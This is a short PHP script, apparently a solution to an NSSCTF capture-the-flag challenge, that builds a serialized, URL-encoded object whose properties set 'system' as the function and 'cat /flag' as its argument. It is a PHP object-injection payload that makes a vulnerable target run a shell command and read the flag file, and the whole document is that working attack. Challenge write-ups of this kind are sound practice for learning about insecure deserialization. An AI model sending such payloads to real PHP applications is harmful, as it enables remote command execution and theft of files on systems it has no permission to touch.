<?php
class lyh{
    public $url = 'NSSCTF.com';
    public $lt = 'system';
    public $lly = 'cat /flag';
}

$a = new lyh();
echo urlencode(serialize($a))
?>